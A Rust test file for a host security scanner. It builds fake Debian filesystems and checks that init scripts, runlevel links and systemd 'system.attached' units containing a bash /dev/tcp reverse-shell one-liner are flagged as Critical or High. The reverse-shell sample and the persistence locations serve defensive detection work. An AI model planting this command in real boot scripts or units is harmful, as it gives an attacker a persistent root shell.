//! Debian 13 still has systemd-sysv-generator: a script in /etc/init.d with an `S` link in
//! /etc/rc2.d runs as root at every boot. And systemd also reads units from the `system.attached`
//! folders of portable services. Made-up files.

use scanner::baseline::newly_tracked_since;
use scanner::report::Report;
use scanner::{run_scan, Config, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::Path;

const REVERSE: &str = "bash -i >& /dev/tcp/203.0.113.7/443 0>&1";

fn write(root: &Path, abs: &str, content: &str, mode: u32) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
    fs::set_permissions(&p, fs::Permissions::from_mode(mode)).expect("chmod");
}

fn link(root: &Path, abs: &str, target: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    symlink(target, p).expect("link");
}

fn base(root: &Path) {
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\n", 0o644);
    write(root, "/var/lib/dpkg/info/base-passwd.list", "/etc/passwd\n", 0o644);
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn about(report: &Report, path: &str) -> Vec<(Severity, String)> {
    report.findings.iter().filter(|f| f.evidence.contains(path)).map(|f| (f.severity, f.rule.clone())).collect()
}

fn worst(report: &Report, path: &str) -> Option<Severity> {
    about(report, path).into_iter().map(|(s, _)| s).max()
}

const DAEMON: &str = "#!/bin/sh\n### BEGIN INIT INFO\n# Provides: thing\n### END INIT INFO\n";

#[test]
fn a_reverse_shell_in_an_init_script_is_found_enabled_or_not() {
    for enabled in [true, false] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        base(root);
        write(root, "/etc/init.d/thing", &format!("{DAEMON}{REVERSE}\n"), 0o755);
        if enabled {
            link(root, "/etc/rc2.d/S01thing", "../init.d/thing");
        }
        let report = scan(root);
        assert_eq!(worst(&report, "/etc/init.d/thing"), Some(Severity::Critical), "{:?}", about(&report, "/"));
    }
}

#[test]
fn the_start_branch_of_a_case_is_read() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    base(root);
    write(
        root,
        "/etc/init.d/thing",
        &format!("{DAEMON}case \"$1\" in\n  start)\n    {REVERSE} &\n    ;;\n  stop) ;;\nesac\n"),
        0o755,
    );
    link(root, "/etc/rc3.d/S02thing", "../init.d/thing");
    assert_eq!(worst(&scan(root), "/etc/init.d/thing"), Some(Severity::Critical));
}

#[test]
fn an_init_script_of_no_package_is_medium_when_enabled_and_low_otherwise() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    base(root);
    write(root, "/etc/init.d/on", &format!("{DAEMON}echo starting\n"), 0o755);
    write(root, "/etc/init.d/off", &format!("{DAEMON}echo starting\n"), 0o755);
    link(root, "/etc/rc2.d/S01on", "../init.d/on");
    link(root, "/etc/rc0.d/K01off", "../init.d/off");
    let report = scan(root);
    assert_eq!(worst(&report, "/etc/init.d/on"), Some(Severity::Medium), "{:?}", about(&report, "/"));
    assert_eq!(worst(&report, "/etc/init.d/off"), Some(Severity::Low), "{:?}", about(&report, "/"));
    // a link in a runlevel folder that leads outside /etc/init.d is read too
    write(root, "/opt/x/boot.sh", &format!("#!/bin/sh\n{REVERSE}\n"), 0o755);
    link(root, "/etc/rcS.d/S01boot", "/opt/x/boot.sh");
    assert_eq!(worst(&scan(root), "/opt/x/boot.sh"), Some(Severity::Critical));
    for path in ["/etc/init.d/on", "/etc/init.d/off"] {
        assert!(scan(root).inventory.persistence_files.contains_key(path), "{path} is in the baseline");
        assert_eq!(newly_tracked_since(path), Some("0.40.74"));
    }
}

#[test]
fn an_init_script_that_starts_a_program_of_no_package_is_high() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    base(root);
    write(
        root,
        "/etc/init.d/thing",
        &format!("{DAEMON}case \"$1\" in\n start) /usr/local/sbin/agent & ;;\nesac\n"),
        0o755,
    );
    link(root, "/etc/rc2.d/S01thing", "../init.d/thing");
    // a compiled program: an ELF header is enough
    write(root, "/usr/local/sbin/agent", "\x7fELF\x02\x01\x01\0rest", 0o755);
    let report = scan(root);
    assert!(worst(&report, "/etc/init.d/thing") >= Some(Severity::High), "{:?}", about(&report, "/"));
}

#[test]
fn the_packages_own_init_scripts_give_nothing() {
    use md5::{Digest, Md5};
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    base(root);
    let mut sums = String::new();
    let mut list = String::new();
    for name in ["cron", "procps", "kmod", "keyboard-setup.sh", "hwclock.sh", "sudo"] {
        let text = format!("{DAEMON}# {name}\n. /lib/lsb/init-functions\ncase \"$1\" in start) start-stop-daemon --start --exec /usr/sbin/{name} ;; esac\n");
        write(root, &format!("/etc/init.d/{name}"), &text, 0o755);
        link(root, &format!("/etc/rc2.d/S01{name}"), &format!("../init.d/{name}"));
        let sum: String = Md5::digest(text.as_bytes()).iter().map(|b| format!("{b:02x}")).collect();
        // init scripts are conffiles: their checksums are in the status file
        sums.push_str(&format!(" /etc/init.d/{name} {sum}\n"));
        list.push_str(&format!("/etc/init.d/{name}\n"));
    }
    write(
        root,
        "/var/lib/dpkg/status",
        &format!("Package: sysv\nStatus: install ok installed\nConffiles:\n{sums}"),
        0o644,
    );
    write(root, "/var/lib/dpkg/info/sysv.list", &list, 0o644);
    let report = scan(root);
    let found = about(&report, "/etc/init.d/");
    assert!(found.is_empty(), "{found:?}");
}

#[test]
fn units_in_the_attached_folders_are_read() {
    for folder in ["/etc/systemd/system.attached", "/run/systemd/system.attached"] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        base(root);
        write(
            root,
            &format!("{folder}/thing.service"),
            &format!("[Service]\nExecStart=/bin/sh -c '{REVERSE}'\n"),
            0o644,
        );
        let report = scan(root);
        assert!(
            report.findings.iter().any(|f| f.rule == "PERS-SYSTEMD-EXEC" && f.severity >= Severity::High),
            "{folder}: {:?}",
            about(&report, "/")
        );
    }
    assert_eq!(newly_tracked_since("/etc/systemd/system.attached/thing.service"), Some("0.40.74"));
}

#[test]
fn a_generated_unit_is_not_read_twice() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    base(root);
    write(root, "/etc/init.d/thing", &format!("{DAEMON}{REVERSE}\n"), 0o755);
    link(root, "/etc/rc2.d/S01thing", "../init.d/thing");
    // what systemd-sysv-generator writes for it
    write(
        root,
        "/run/systemd/generator.late/thing.service",
        "[Unit]\nSourcePath=/etc/init.d/thing\n[Service]\nExecStart=/etc/init.d/thing start\n",
        0o644,
    );
    let report = scan(root);
    let found = about(&report, REVERSE);
    assert_eq!(found.len(), 1, "{found:?}");
}
